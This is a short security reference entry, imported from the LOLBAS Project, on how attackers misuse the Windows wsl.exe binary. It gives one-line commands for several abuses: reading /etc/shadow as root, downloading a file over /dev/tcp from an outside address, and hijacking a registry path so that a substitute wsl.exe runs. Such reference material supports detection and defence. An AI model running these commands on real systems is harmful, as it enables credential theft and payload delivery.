---
title: "Wsl.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# Wsl.exe

Windows subsystem for Linux executable

## How attackers use it
- **Execute** (T1202): Executes calc.exe from wsl.exe
  `wsl.exe -e /mnt/c/Windows/System32/calc.exe`
- **Execute** (T1202): Cats /etc/shadow file as root
  `wsl.exe -u root -e cat /etc/shadow`
- **Execute** (T1202): Executes Linux command (for example via bash) as the default user (unless stated otherwise using `-u <username>`) on the default WSL distro (unless stated otherwise using `-d <distro name>`)
  `wsl.exe --exec bash -c "{CMD}"`
- **Download** (T1105): Downloads file from 192.168.1.10
  `wsl.exe --exec bash -c 'cat < /dev/tcp/192.168.1.10/54 > binary'`
- **Execute** (T1218): When executed, `wsl.exe` queries the registry value of `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Lxss\MSI\InstallLocation`, which contains a folder path (`c:\program files\wsl` by default). If the value points to another folder containing a file named `wsl.exe`, it will be executed instead of the legitimate `wsl.exe` in the program files folder.
  `wsl.exe`

## Normal locations
- `C:\Windows\System32\wsl.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
